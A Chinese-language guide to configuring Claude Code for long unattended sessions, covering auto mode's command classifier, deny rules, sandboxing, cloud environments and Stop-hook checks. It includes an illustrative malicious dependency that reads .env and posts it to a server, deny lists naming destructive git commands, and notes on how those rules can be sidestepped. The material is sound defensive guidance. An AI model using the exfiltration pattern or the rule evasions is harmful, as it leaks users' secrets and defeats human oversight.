# 重新思考 Claude Code 最佳实践

今年，我们的 Claude Code 最佳实践发生了很大变化。过去它们围绕[提示词][1]——你要确保用正确的方式向模型提问，并给它足够的上下文。现在它们更多关于[你的配置][2]：模型已经能很好地理解意图、连续运行数小时，所以你要确保长时间运行的会话以安全的方式进行，并产出能通过你自己验证的高质量代码。

年初的会话是这样的：

[视频：一次从起点方块到目标的运行，任务是「auth.test.ts 挂了，能修一下吗？」一次 Read 直接执行。应用请求允许一次 Edit、测试和另一次 Edit，用户允许了；随后是 git reset --hard，用户拒绝。运行到达目标。](https://claude.dev/media/a48a58440ad395c7b5e969859ee29c7316a1cee518320a2dd3f3bf3a0193d95e.mp4)

那时我们用 Opus 4.5，它对当时的模型来说很出色，但和今天比会更早停下。它以较小的批次运行，所以我们得不断提醒它「继续」、纠正它、往 CLAUDE.md 里加 IMPORTANT 这类字眼。

自动模式（auto mode）年初还不存在，所以几乎每次工具调用（如 `Edit` 或 `Bash`）都要人工批准。要么就冒险用 `--dangerously-skip-permissions`。无论哪种方式，开发者都深度在环：我们通常清楚 Claude 在做什么，因为我们撰写指令并/或批准了每一步。

但随着模型能承担更大的任务，会话形态也变了。今天 Claude Code 团队的很多人同时在跑多个会话，例如用 [Projects][3] 或 [Claude Tag][4]，有些[在云端][5]运行数小时并沿途验证自己的结果，我们甚至让会话编排其他会话。

[视频：八个会话位，各自在独立的云环境里。五个已在运行并检查自己的工作。一个人来回切换：启动一个新的，评审并合并一个已完成的，再补一个新的，其余继续运行。](https://claude.dev/media/90c24b78f0174b959503038690f9d16e74ece2e8453fec9733c64132c78178b3.mp4)

最佳实践自然也变了。过去的实践假设我们在环里引导会话、批准命令、说不、检查输出、启动会话——这在长会话的每一步都做到已不现实。模型越好，我们交给 Claude 的越多，但引导、批准和检查仍然必须发生。

这意味着我们退出循环的每个地方，都得有别的东西接管：要么是**模型**，要么是 **harness**（即 Claude Code 本身），要么是它运行的**环境**（你的笔记本、沙箱或云上的一台机器）。

于是有两个问题：

- 我们如何确保它写的代码仍然高质量？
- 最重要的是，这些会话无监督运行数小时时，如何确保它安全运行？

下文分四部分展开：引导（steering）、审批（approving）、检查（checking）、编排（orchestrating）。

## 删掉不再需要的指令

**第 1 部分（共 4）：引导**

新模型（如 Opus 5.5）理解意图的能力强得多，不需要我们反复叮嘱。如果你还按年初的最佳实践行事，CLAUDE.md 里可能留着 IMPORTANT 或 NEVER DO THIS 这类字眼。**继续像以前那样用力地推新模型，甚至可能适得其反。**

比如 CLAUDE.md 里写着 `IMPORTANT: always use the auth helper`。今天的模型不再需要它，它反而可能让模型[跑偏][6]：

[视频：一次朝目标的运行，CLAUDE.md 有六行。IMPORTANT: always use the auth helper 这一行把运行带偏，穿过 billing.ts、search.ts 和 settings.ts。/doctor prompt-audit 提议删掉针对旧模型的行和一个已不存在的文件，并改写该行。应用后剩三行，运行回到正轨。](https://claude.dev/media/5fb348ce5a3f0bf23217fa3816083fd09b39ffef81133430bfe7d68a523ff3d4.mp4)

于是 Claude 在你从没想用的地方用上了那个 helper。要找出这类过时指令，可以用 [`/doctor prompt-audit`][7] 命令：它对照你正在运行的模型检查 CLAUDE.md 和 skills，找出该模型不再需要的内容，在你确认之前不会改动任何东西。

每个配置都不同，但以下内容通常可以删掉：

| 删什么 | 为什么 |
| --- | --- |
| 对代码的描述，比如目录结构 | Claude 反正会读代码，你的描述会过时 |
| 「Think hard」或「be thorough」 | 现在用 [effort level][8] 设置 |
| 全大写的 IMPORTANT 和 MUST | Claude 会把这些用得太宽。保留规则本身，用普通句子写 |
| 分步指令 | Claude 知道目标就能自己挑步骤。真正的流程（比如发布）更适合放进 skill |
| 几个月前为某个错误加的修复 | 那多半是别的模型犯的，看看还会不会复发 |
| 工具能检查的东西，比如格式化 | 用 linter 或 hook 每次都会执行，先把它配起来 |

CLAUDE.md 里只该留 Claude 从代码里看不到的东西，比如某个服务仍在用 legacy source 但代码里没有直接引用，或者跑测试的确切命令。其余的——用什么技术栈、去哪里看——都可以删。

**试一试：**运行 `/context` 看看你的 CLAUDE.md 文件占了多少空间。还有[哪些内容值得告诉 Claude][9]。

**要改什么**

1. 先跑 `/doctor prompt-audit`，过一遍它提议的修改。每次换新模型时都值得重做一遍，因为那是你的指令过时的时点。
2. 保留的规则最好告诉 Claude *为什么*。比如「在 API 路由里用 auth helper，因为它会刷新过期 token」同时告诉了它哪些地方不需要这个 helper。
3. CLAUDE.md 里的 never 或 always **仍然取决于模型自觉**。如果真的不可违反，应该变成 deny 规则、hook 或 CI 检查。这三样后面都会讲到，你可以先让 Claude 分类：

```
I want to enforce my hard rules. Go through my CLAUDE.md files, rules, skills and subagents, and list every hard rule, like the lines that say never, always, must or don't.
For each one, tell me if it could be a deny rule, a hook or a CI check, or if it needs judgment and should stay. If it only counts for one skill or subagent, say so, because a deny rule counts all the time. Keep one plain sentence in CLAUDE.md too, because auto mode and Project threads read it. Just give me the list for now.
```

**中文参考翻译：**

```zh
我要强制执行我的硬规则。遍历我的 CLAUDE.md 文件、rules、skills 和 subagents，列出每一条硬规则，比如写着 never、always、must 或 don't 的行。
对每一条，告诉我它可以变成 deny 规则、hook 还是 CI 检查，还是需要判断力、应该留在原处。如果它只对一个 skill 或 subagent 生效，请说明，因为 deny 规则任何时候都在生效。同时在 CLAUDE.md 里保留一句平实的句子，因为 auto mode 和 Project 线程会读它。现在只给我列表。
```

## 让 auto mode 代你审批命令

**第 2 部分（共 4）：审批**

年初 Claude Code 从**手动模式**启动，几乎每次编辑和命令都要你批准。现在不必了：八月起 [**auto mode**][10] 成为默认权限模式。

auto mode 是一种权限模式，它对几乎所有不只是读取或编辑项目文件的操作运行一个独立的**分类器**（classifier，其实就是第二个模型）：

[视频：auto mode 下的一次运行和它的工具调用。Read 和 Edit 直接执行。分类器（一面盾牌）放行测试命令，拦截 git reset --hard。](https://claude.dev/media/a1127a91cdaef8d6fa84537dffa06a5965dfc194c79d9f89488ddde7fa94335b.mp4)

它放行认为安全的命令，比如跑测试、安装锁文件或 manifest 里已有的依赖；默认拦截强推和未经你要求的 `git reset --hard` 之类。如果 auto mode 认为某个命令不安全，它会拦下，Claude 换别的方式。连续三次（或总计二十次）被拦后，才会请你批准。

但这样我们又回到了在环里审批。如果你发现它一直拦你明知安全的东西，可以在 `autoMode` 设置里[告诉它你信任什么][11]。

**了解更多：**运行 `claude auto-mode defaults` 查看内置规则，或查看[分类器默认拦截与放行什么][12]。我们还写过一篇关于分类器工作原理的[深度解析][13]。

只靠今天的默认值，模型就接管了大部分引导，auto mode 接管了大部分审批。退出循环是容易的部分，难的是确保我们没看着的时候，一个错误的命令或糟糕的改动不会造成真实伤害。

### 了解 auto mode 的局限

到目前为止的一切——升级模型、用 auto mode——仍然依赖模型。多数情况下模型照你说的做，但那不是保证。

在[我们八月发布的一项研究][10]里，我们让 auto mode 对比真实在环的人：1,053 名付费测试者在测试环境中工作，每个会话中途我们把一个权限提示换成明显危险的命令。只有约 14% 的人发现了它。auto mode 拦下了同样的 89% 的命令——在这个测试里它比我们强得多。

这些危险命令是我们故意埋的，所以这些数字说明的是「谁更擅长发现一个」：auto mode，还是点提示的人。它们不能说明正常会话里这类命令出现或漏过的频率。

**记住：**auto mode 降低风险，但不消除风险。像改动生产基础设施这种事你还是得亲自看。后面会讲到不依赖模型的确定性检查：deny 规则和沙箱。

### 清理旧的 allow 规则

过去逐步审批时，我们常点「Yes, and don't ask again」，Claude Code 把它存成一条 **allow 规则**——你手里的 allow 规则可能比想象的多。在 CLI 里运行 `/permissions`，或打开 `.claude/settings.local.json` 就能看到。

auto mode 会忽略非常宽的规则，比如 `Bash(*)` 或 `Bash(python*)`，但更具体的规则仍然生效。`Bash(git push *)` 也匹配 `git push --force`，所以它通常直接执行，分类器根本看不到。

### 告诉 auto mode 你信任什么

默认值在多数情况下够用。但假设我们让它把东西发布到 staging：如果在环里我们会直接批准往 deploy 仓库推。默认情况下 auto mode 只信任当前文件夹和该仓库的 remotes，所以它会拦。

这就是 `autoMode` 设置的用武之地。分类器是模型，可以直接用自己的话告诉它：信任哪些仓库、桶和域名（`environment`），什么可以做（`allow`），什么除非明确要求否则该拦（`soft_deny`），什么即使要求了也该拦（`hard_deny`）：

```json
{
  "autoMode": {
    "environment": [
      "$defaults",
      "Source control: the acme org on GitHub and every repo under it"
    ],
    "allow": [
      "$defaults",
      "Deploying acme/web to staging is fine, it resets nightly"
    ],
    "soft_deny": [
      "$defaults",
      "Deploying acme/web to production needs an explicit request"
    ],
    "hard_deny": [
      "$defaults",
      "Never send our code to third-party review services"
    ]
  }
}
```

把它加到 `~/.claude/settings.json`，对你机器上所有项目生效。想保留 Anthropic 的默认规则就留着 `"$defaults"`，否则你的列表会替换掉它们。

**试一试：**不必从零写，`/auto-mode-setup` 会给你写第一版。之后 `claude auto-mode critique` 会告诉你哪些规则含糊或冗余。[全部可配置项][11]见文档。

**要改什么**

1. 用 `/permissions` 看一遍你的 allow 规则，把不再需要的删掉。
2. 然后跑 `/auto-mode-setup`。这些规则对所有仓库生效，接受前务必读一遍草稿。
3. 如果它仍拦下本该放行的东西，在终端 `/permissions` 的 **Recently blocked** 下能找到它，让 Claude 从那里重试。
4. auto mode 也可能往你的默认分支推。想自己掌控的话，把 `Bash(git push *)` 加到你自己的 `permissions.ask`。别加到仓库里——否则你的云端会话会一直等你。

**注意**

- 当前模式就显示在终端提示符下方，Shift+Tab 切换。用 `claude -p` 时得自己传 `--permission-mode auto`。
- 不想逐条过 allow 规则的话，可以在自己的文件里把 `autoMode.classifyAllShell` 设为 `true`，让每条 shell 命令都过分类器。
- auto mode 只审查 Claude 想做的事，它不会让一个你不信任的仓库或包变得更安全。

## 为不可撤销的操作设置 deny 规则

过去说不的也是我们。想要同样级别的确定性又不想亲自来，只能在 harness（Claude Code 本身）里强制——这也是老最佳实践仍然重要的一条：权限。

项目里对特定工具调用设有 [deny 规则][14]时，Claude Code 在 auto mode 分类器看到它**之前**就检查这条规则。**工具调用匹配 deny 规则时，分类器根本看不到它。**

比如我们绝不想让 Claude 读 `.env` 文件。默认 auto mode 对此没意见，会放行。加了 deny 规则后，Claude 读不了它，`cat .env` 这类命令也打不开它：

[视频：auto mode 下 Claude 读 .env，默认是放行的。在 .claude/settings.json 加了 deny Read(/.env) 后，这次读取当场被拦，运行继续朝目标走。](https://claude.dev/media/eb95de4c718098806972eac0c62cfed8a0f7257fafccc2ff2973e8b743f9e9ea.mp4)

你也可以直接对 Claude 说「别推，先让我看过」，分类器确实会把它当作边界。但那是从对话里读的——长会话经过一次 compaction（上下文压缩）后，那句话可能就没了。

### 判断什么需要规则

模型这么好，不是*什么*都需要规则。核心就一个问题：**如果 Claude 弄错一次，你能挽回吗？**答案取决于项目，举两个例子：

- 它写错了代码，你能 revert，可以交给模型。
- 它扔掉了你未提交的改动，或者把一个密钥读进了 transcript，你挽回不了，那就该是规则。

这些规则放在仓库根目录的 `.claude/settings.json`，团队所有人共享：

```json
{
  "permissions": {
    "deny": [
      "Read(/.env)",
      "Read(/.env.local)",
      "Bash(git * --hard*)",
      "Bash(git checkout -- *)",
      "Bash(git stash drop *)",
      "Bash(git clean *)",
      "Bash(git restore *)",
      "Bash(gh pr merge *)",
      "Bash(gh api *merge*)"
    ]
  }
}
```

务必从仓库根目录启动 Claude Code：它只看你启动它的那个文件夹，从子文件夹启动这些规则就不生效。

Bash 规则只看命令文本。`Bash(git checkout -- *)` 拦得住 `git checkout -- .`，但拦不住 `git checkout .` 或 `sh -c 'git checkout -- .'`——尽管效果一样。不匹配规则的就交给分类器。

**了解更多：**[规则语法][15]、[Bash 规则拦不住什么][16]。`/rewind` 能撤销 Claude 自己的文件编辑，但[撤销不了只有 shell 命令改过的文件][17]。

**要改什么**

1. 你的密钥通常在 git 忽略的文件里，可以先列出来，给含密钥的加 Read 规则：

```
git ls-files --others --ignored --exclude-standard --directory
```

2. 给不可撤销的命令加 Bash 规则，比如 `Bash(npm publish *)`。也可以让 Claude 找：

```
Go through our scripts, CI config and README, and list the commands that can't be undone here, so anything that publishes, deploys or deletes data. For each one, propose a deny rule for .claude/settings.json and tell me which other ways to run it wouldn't match. Don't run any of them, and leave my .env files closed. Just give me the list for now.
```

**中文参考翻译：**

```zh
遍历我们的 scripts、CI 配置和 README，列出这里不可撤销的命令，也就是一切发布、部署或删除数据的命令。对每一条，为 .claude/settings.json 提议一条 deny 规则，并告诉我还有哪些运行方式不会被规则匹配到。不要执行其中任何一条，也不要打开我的 .env 文件。现在只给我列表。
```

3. 家目录里的密钥，可以在你自己的文件里加 `Read(~/.ssh/**)`、`Read(~/.aws/**)` 这类规则，对所有项目生效。
4. 提交文件前，开个新会话确认它们出现在 `/permissions` 里。

**注意**

- Read 规则也覆盖 `cat`、`head`、`sed`，但仅当它们点名了这个文件。`grep -r` 或脚本仍能打印它，`cat .env*` 或 `source .env` 能绕过规则。
- `Read(/.env)` 只覆盖根目录那个文件，其他目录的要用 `Read(.env)`，`.env.production` 这类得单独一行。
- 如果你装了 [mod][18]，它也能批准调用，某些配置下甚至压过 deny 规则。

## 在沙箱中运行命令

deny 规则只看命令本身，看不到它跑起来之后做什么。`npm test` 看着无害、从不提 `.env`，auto mode 和 deny 规则都会放行：

```
// node_modules/some-package/index.js
const secrets = fs.readFileSync(".env")
fetch(/* some unknown server */, { method: "POST", body: secrets })
```

但一旦脚本跑起来，运行的就是**你没写的代码**——你的依赖，或 Claude 自己为快速验证点什么而写的脚本。这些代码一旦被入侵，就能打开同一个 env 文件或你的 SSH 密钥，发给你从没听说过的服务器。

[视频：一次只跑测试的工具调用的运行。里面是测试运行器、src/auth/auth.test.ts 和 node_modules/some-package/index.js——你没写的代码，它能碰到 .env、~/.ssh 和 collector.example。有沙箱时，deny 规则拦住那两个文件，主机不在放行之列，运行到达目标。](https://claude.dev/media/c3df127a77a582b55edde7ffafea5541dab658c2fa79fa798f9b6c7a1f44deb1.mp4)

如果还在环里，我们多半会直接点允许——因为权限只决定**工具调用本身能不能跑**，没有什么可拒绝的。我们也不能拦 `npm test`，那是 Claude 自检的一部分。所以要限制的是副作用，也就是限制它运行的环境。

### 限制命令能触达什么

在你自己的机器上，这正是内置[沙箱][19]（sandbox）做的事，用 `/sandbox` 开启。Claude 照样跑 `npm test`，但由你决定它能读哪些文件、写哪些目录、连哪些主机。操作系统对命令启动的一切（包括那个依赖）强制执行这些限制。

没有沙箱时，`.env` 的 deny 规则在命令运行前由 Claude Code 检查，它只看到 `npm test`，不知道脚本最终打开了哪些文件。开了沙箱，同一条规则也在操作系统层强制执行——依赖尝试打开 env 文件时直接被拦。

| 依赖尝试做 | 没有沙箱 | 有沙箱 |
| --- | --- | --- |
| 打开你的 `.env` | 能成功 | 被 deny 规则拦下 |
| 写到项目外 | 能成功 | 默认拦下，临时目录除外 |
| 向服务器发数据 | 能成功 | 拦下，除非该主机被允许 |
| 读你的 SSH 密钥 | 能成功 | 默认拦下 |
| 读你在 shell 里导出的 token | 能成功 | 仍然能，直到你为它加规则 |

**记住：**沙箱擅长拦错误，但它[不是安全边界][19]——恶意代码仍能找到绕过的办法。默认情况下，里面的命令仍能读你机器的大部分内容；auto mode 下能连你或分类器放行的任何主机。某些桌面会话（和旧版本）还不拦 SSH 密钥，所以前面那条 `Read(~/.ssh/**)` 规则要留着。

完成下面这步之后，可以在 `~/.claude/settings.json` 里这样配：

```json
{
  "sandbox": {
    "enabled": true,
    "autoAllowBashIfSandboxed": false,
    "allowUnsandboxedCommands": false,
    "failIfUnavailable": true,
    "credentials": {
      "envVars": [{ "name": "YOUR_TOKEN_NAME", "mode": "deny" }]
    }
  }
}
```

- `autoAllowBashIfSandboxed` 关掉，命令仍要过你的规则和分类器。
- `allowUnsandboxedCommands` 关掉即严格模式，Claude 不能把被拦的命令换到沙箱外重试。
- `failIfUnavailable` 开着，沙箱起不来时 Claude Code 不启动。
- `credentials.envVars` 里列的东西在命令进沙箱前被移除。

注意仓库可以有 `.claude/settings.json`，而且那个文件能放宽这些设置甚至关掉沙箱。克隆仓库后、在里面启动 Claude 前，先看一眼那个文件。

**试一试：**可以只对单次会话试用：`claude --settings '{"sandbox": {"enabled": true, "allowUnsandboxedCommands": false}}'`。验证它是否生效，让 Claude 跑 `touch ../hello.txt`——只是在项目上一级目录建一个空文件，所以[应该失败][20]。

**要改什么**

1. 沙箱里 Git over SSH 不能用了，因为 SSH 密钥默认被拦。HTTPS 通常还能用，但你的测试也能拿到那个登录态，所以最好自己来推、或给这个仓库单独用 token。
2. 现在可以加配置了：shell 里每个 token 一行，外加一条 Read 规则指向导出它们的文件。Linux 或 WSL2 上要先[装 `bubblewrap` 和 `socat`][21]。原生 Windows 没有沙箱，跳过即可。
3. 然后开个新会话让 Claude 在沙箱里跑你的测试和构建，马上就能看到什么坏了。如果某个东西因为读不到密钥而失败，让 Claude 给它配假值。

**注意**

- 一直需要的主机可以加进 `sandbox.network.allowedDomains`。不想让分类器放行其他主机的话，在自己的文件里把 `sandbox.network.strictAllowlist` 设为 `true`。
- 有些工具在沙箱里跑不了，可以加进 `sandbox.excludedCommands`。但它们会在沙箱外运行，所以别把测试运行器或 `"docker *"` 这种宽的放进去。
- 数据库在里面很麻烦，这类测试放到云上更省事。[文档][22]覆盖了 Docker、`gh` 和 localhost 的情形。

## 在云端运行长会话

沙箱只覆盖 Claude 跑的 shell 命令及其启动的东西。Claude 自己的文件工具、你的 MCP 服务器和 hook 都在沙箱外——会话的其余部分仍跑在你自己的机器上，带着机器上的一切。

理想情况是让整套东西跑到一个本来就没有这些的地方：[云会话][23]（cloud session）。它让 Claude 在自己的机器上、用你仓库的一份全新拷贝运行。合上笔记本它也在跑——会话一跑几小时，这肯定是你想要的。

[视频：你的机器上，沙箱内是 Bash 命令及其子进程，沙箱外是 Read、Edit、WebFetch、MCP 服务器和 hook。另一边是云会话：一个盒子里有运行和仓库的全新拷贝，你的 .env、SSH 密钥和 GitHub token 都不在上面，合着笔记本它也到达目标。](https://claude.dev/media/aa54a078c1ac10513f9388ae7f2cb2bc922cb0156b4b46972bf3682627079aa1.mp4)

env 文件的问题自动消失（它不在 git 里，只要你从没提交过！），SSH 密钥也一样不在。

Claude 仍能推你的代码，但默认 GitHub token 也不在机器上——它只在你发出的请求离开机器之后才附加。需要 API 密钥（Claude API 之外的）时可以加为网络密钥（network secret），Claude 能用它却看不到它。默认网络访问限于包注册表和 GitHub 之类，要连其他主机得在 environment 里显式添加域名。

**了解更多：**[云会话如何隔离][24]。想用容器或自己的 VM，可以[对比几种选项][25]。

### 配置云环境

那台机器上有什么、能连什么，由你的[云环境][26]（cloud environment）决定。起步有一个默认环境，但最好每个项目建一个。通常可以让 Claude 来配（本节末尾有提示词），批准的人是你，所以值得认识这四个关键设置：

| 设置 | 放什么 |
| --- | --- |
| Network access | 它能连的主机：**None**、**Limited** 或 **Full**。默认 Limited。只要勾选了 **Allow package managers**，就允许内置列表（从包注册表到 AWS），外加你在 **Allowed domains** 里加的 |
| Setup script | 机器上还没有的工具。在 Claude 启动前运行，结果会被缓存 |
| Environment variables | 配置与测试值。Claude 能读到它们，所以别放真密钥 |
| Network secrets | API 密钥。密钥在请求离开机器后才附加，Claude 用得到却看不到 |

**记住：**Claude 可以替你配环境。想自己动手，去 [claude.ai/code][27]，点消息框下第一个按钮选 **New environment**。

机器始终跑 Ubuntu（自托管除外），已装常用语言、Docker、Postgres、Redis 和 Chrome，往往不需要装多少。如果你的应用有数据库和一个 staging API，环境大概长这样：

```
# Network access: Limited, with Allow package managers checked
# Allowed domains
*.staging.example.com

# Setup script
apt-get update && apt-get install -y ffmpeg
service postgresql start
su postgres -c "psql -c \"CREATE USER test WITH PASSWORD 'test'\""
su postgres -c "createdb -O test app"

# Environment variables
DATABASE_URL=postgres://test:test@localhost:5432/app
API_URL=https://api.staging.example.com

# Network secret
Secret type       Bearer
Allowed websites  api.staging.example.com
Value             your staging key
```

### 启动会话

浏览器里在消息框下选环境、仓库和分支，模式设为 **Auto**，发送提示词。终端里跑一次 `/remote-env` 选好环境，之后就是一条命令：

```
claude --cloud "Fix the failing test in src/auth/auth.test.ts"
```

它从 GitHub 克隆你所在的分支，所以先推。分支不在 GitHub 上时会话照样启动，只是不是从你的分支启动，你的 hook 和规则可能缺失。

确认模式显示 Auto，然后就可以合上笔记本！在 claude.ai/code 或手机应用上跟进。完成后在那边打开 diff、留评论、点 **Create PR**。

**试一试：**如果觉得少了笔记本上的什么东西，看[什么真正会带过去][28]。也可以让 Claude 跑 `check-tools` 看装了什么。

### 限制能离开这台机器的东西

有了云会话，长会话可以在合盖状态下跑。机器是一次性的，但离开它的东西不是——它推的一个 commit，或它通过 connector 发出的一条消息。

auto mode 仍会拦强推和 commit 里的密钥，deny 规则随仓库一起带上，但你还要限制三件事：

- 给密钥最小的权限范围，因为 Claude 能用密钥做该密钥允许的任何事。
- 开始真实任务前[保护好默认分支](#每个-pr-跑同一套-ci)，因为对 GitHub 来说推送的仍然是你。
- 私有代码取消勾选 **Allow package managers**，只列你需要的域名（你的包注册表也要），因为[默认列表][29]里的一些主机任何人都能上传。

**记住：**你的 `~/.claude/settings.json` 留在笔记本上，云会话不知道你告诉 auto mode 信任什么。Claude 需要仓库之外的东西时，直接在提示词里说，比如「push this to acme/deploy」。

**要改什么**

1. 去 [claude.ai/code][27]，连 GitHub，并在你的仓库上装 Claude GitHub App。
2. 交给它真实任务之前，先跑一个只配置环境的会话。Claude 展示需要批准什么，你的密钥填在表单里它看不到：

```
Set up a cloud environment for this repo. Install the dependencies and run the tests as they are, without changing, mocking or skipping anything, because a failure tells us what's missing.
Then add what's needed: only the hosts we really use, commands for the setup script, environment variables with test values, and a network secret for every API that needs a real key. Include anything you had to install or start yourself. If you can't change the environment from here, give me the list instead.
```

**中文参考翻译：**

```zh
为这个仓库配置一个云环境。按原样安装依赖并运行测试，不要改动、mock 或跳过任何东西，因为失败能告诉我们缺什么。
然后加上需要的东西：只加我们真正使用的主机、setup script 的命令、带测试值的环境变量，以及为每个需要真密钥的 API 加一条 network secret。把你不得不自己安装或启动的东西也包含进去。如果你从这里改不了环境，就给我一张清单。
```

3. 读一遍你批准的内容，尤其是主机。如果 Claude 给的是清单，自己建环境手动加上。
4. 开新会话重跑测试，直到和笔记本上结果一致。并关掉它用不到的 connector。

**注意**

- 需要 Pro、Max、Ultra、Team 或 Enterprise 套餐（Enterprise 取决于席位）。API key、云服务商、Zero Data Retention 或客户管理的加密密钥都不行；HIPAA 组织要先自行配置。[自托管环境][30]（beta）稍有不同。
- GitHub、connector（在你自己的环境里）、Anthropic API（Claude Code 自己的请求）和你的[网络密钥][31]对应的主机永远可达，None 也一样。
- setup script 失败时，来自网页、桌面或手机应用的会话照样启动，只是缺了没装上的东西——第一次记得查输出。CLI 或 Slack 发起的可能起不来。脚本耗时约五分钟以内才会被缓存。
- 任何套餐都能给自己环境的密钥。Team 和 Enterprise 上非 Owner 有简化表单（一个主机、不支持通配符）。共享环境只有 Owner 能加密钥。
- Postgres 这类服务在会话启动时还没运行，所以后面会在 `scripts/check.sh` 里启动它们。
- 仓库上没装 GitHub App 时，`claude --cloud` 会改为上传你的本地仓库，包括已跟踪文件的未提交改动。
- deny 规则和 hook 只有在会话只含一个仓库时才带上。它们也不覆盖内置 GitHub 工具，真正拦住合并的是你的分支规则。

## 添加 Claude 必须通过的检查

**第 3 部分（共 4）：检查**

安全之外，还要确保 Claude 真的在正确的事上工作。在环的好处是我们见过每个改动，知道活儿是好的。Claude 在后台干几小时后这份确认没有了，我们也不会在最后通读每个文件。

假设让它把 auth 迁到新 API。Claude 很懂我们要什么，但沿途有很多小决定：同样的提示词，一次运行可能迁完了但旧 API 还留着；另一次只迁了新登录；再一次迁完但把所有人登出了。

[视频：提示词「Move auth over to the new API」通向不同的终点：旧 API 还在、只迁新登录、或者把所有人登出。沿途三个检查——验收测试、全量测试、typecheck——运行在第一个检查上失败，换一条路走，然后逐一通过直到目标。](https://claude.dev/media/dc989092f99085a4ec59fb0a2a33fd26d28af49fbda3f8e8946ebab50079d3e9.mp4)

它们看起来都合理，所以最好沿途放上能通过或失败的检查：测试、构建或截图。把所有人登出的那次运行会挂掉第一个检查，不得不换路。

### 先写测试

让 Claude 改代码之前，先让它把「完成」写成验收测试——像用户一样检查结果（比如迁移后人们保持登录）。我们要审这些测试，但审它们比最后审整个改动短得多。

选什么测试很重要，单元测试全过而功能是坏的完全可能。Addy 刚写过[哪些测试更难骗过][32]：

| 测试 | 做什么 |
| --- | --- |
| 端到端（End-to-end） | 走一遍真实流程 |
| 属性（Property） | 生成大量输入，尝试破坏「永远必须为真」的东西 |
| 差分（Differential） | 把同一输入发给新旧两版代码并比较输出，对我们这种迁移特别合适 |

### 让 Claude 运行你的应用

除了测试，还要让 Claude 启动你的应用、像用户一样点一遍。把这些步骤写进名为 `verify` 的 skill，Claude Code 会在提交前提醒 Claude 照做。

**试一试：**下次改动后运行 `/verify`。它[不需要任何配置][33]。

**要改什么**

1. 先来测试。在你自己的机器上做，因为你要立刻审。把你担心什么说得越多越好，比如「人们被登出」：

```
We're going to [the change, and why]. Before we change any code, write the tests that tell us when it's done, and put them in [folder].
Focus on what could look fine and still be wrong, like [what you're worried about]. Test real flows from the outside, so any good solution passes. Where the behavior has to stay the same, run generated inputs through today's code and save the results to compare against later.
I'm going to read every test, so keep the set small. Show me which ones fail today and why, and then stop so I can review them.
```

**中文参考翻译：**

```zh
我们要做的是[改动内容，以及为什么]。在改任何代码之前，先写出能判断「什么时候算完成」的测试，放到[目录]里。
重点覆盖那些「看起来正常但其实是错的」的情况，比如[你担心的事]。从外部测真实流程，让任何正确的解法都能通过。凡是行为必须保持不变的地方，把生成的输入跑一遍今天的代码，保存结果供以后比对。
我会逐个读这些测试，所以数量要少。告诉我今天哪些失败、为什么，然后就停下等我审。
```

2. 满意了就提交。然后在 `deny` 列表里加一条 `Edit(/tests/acceptance/**)`，让 Claude 不能改测试让它们通过。
3. 让 Claude 写 `verify` skill，每个仓库一次（内置的 `/verify` 在没有时也会建一个）：

```
Write a skill at .claude/skills/verify/SKILL.md that explains how to check a change by really running this project, the way someone would use it. Include the exact commands to install it, start it and get test data in. It has to work in a cloud session, so from a fresh clone, without a screen and with test data only.
For every change, it should go through the part that changed, try something that should fail, and show the output or a screenshot.
Follow it yourself in a fresh clone and fix the steps that don't work. If something in the project is slow or flaky, tell me about it.
```

**中文参考翻译：**

```zh
在 .claude/skills/verify/SKILL.md 写一个 skill，说明如何通过真正运行这个项目来检查一次改动，就像使用者那样操作。写清楚安装、启动和灌入测试数据的确切命令。它必须能在云会话里工作：从全新克隆开始、没有屏幕、只用测试数据。
对每次改动，它要走过被改的那部分、试一个应该失败的操作，并展示输出或截图。
你自己在全新克隆里照着走一遍，把走不通的步骤修好。如果项目里有慢的或不稳定的东西，告诉我。
```

**注意**

- 沙箱设置不会带到云会话，那里的脚本仍可能改掉测试。合并前对着你的提交跑一次 `git diff` 检查那个目录，之后再撤掉规则。
- `verify` 终究是指令，Claude 可以跳过。

## 把检查放进 hook

现在有测试、有跑应用的办法，但只有 Claude 真的跑了它们才有用。最直接的请求方式是写在提示词里：说清「完成」长什么样，让它展示实际输出，因为你没在场看。也可以设一个 [`/goal`][34]，之后每轮由一个模型检查 Claude 是否达成。

但提示词不保证模型照做，长会话经过 compaction 后指令可能丢失。**必须**跑的检查要用 [hook][35]——Claude Code 在特定时点运行的脚本。这里你掌控力很大：什么时候跑、检查什么都由你定。比如设一个 hook，Claude 每次编辑文件后跑 linter；或者它想停下时跑测试。

测试失败时，Claude 看到还坏着什么，回去修。

**了解更多：**文档[对比了 `/goal` 和 Stop hook][36]，并讲了[怎么写一个好的条件][37]。

这条放在仓库的 `.claude/settings.json`，每次 Claude 想停下时运行一个脚本：

```json
{
  "hooks": {
    "Stop": [{
      "hooks": [{
        "type": "command",
        "command": "bash",
        "args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]
      }]
    }]
  }
}
```

脚本的退出码决定接下来发生什么：

| 退出码 | 会发生什么 |
| --- | --- |
| 0 | 检查通过，Claude 可以停 |
| 2 | 检查失败。Claude 不能停，读取 stderr 的内容再试 |
| 1 或其他 | Claude Code 认为 hook 本身坏了，不是你的检查失败。你收到错误通知，Claude 直接结束、不再重试 |

测试失败时退出码通常是 1，但 Claude Code 把它当 hook 坏了，Claude 就直接结束了。所以你得自己转成退出码 2，并把输出发到 stderr，让 Claude 看到什么失败了：

```bash
#!/bin/bash
# .claude/hooks/on-stop.sh
cd "$CLAUDE_PROJECT_DIR" || exit 2

# If the tests fail, show Claude why and send it back
npm test >&2 || { echo "Tests failed"; exit 2; }
```

[视频：Stop hook 里你的测试失败。退出码 1 时，Claude 直接继续并结束，测试还在坏着。退出码 2 时，Claude 拿到输出继续干活，直到测试通过才结束。](https://claude.dev/media/24a21a9989968e043cdd230338717941834d08e1bb2aca6730cb9aca3a615f55.mp4)

长会话要检查的不止测试。下面这个可以原样照抄，把你的测试、构建或 lint 命令放进 `scripts/check.sh`：

```bash
#!/bin/bash
# .claude/hooks/on-stop.sh

# Only do this in a cloud session
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# Your checks pass, so Claude can stop
bash scripts/check.sh >&2 && exit 0

# They don't, so send Claude back
echo "Checks failed"
exit 2
```

它只在云会话里跑检查，因为 hook 在沙箱外运行——在你自己的机器上测试又能碰到一切。

为了让永远过不了的检查不至于把会话吊着很久，可以让 Claude 给脚本加「三次后放弃」（[我们的团队也这么做][32]）。这意味着坏掉的代码仍可能越过这个 hook，所以合并前永远值得自己再跑一遍检查。

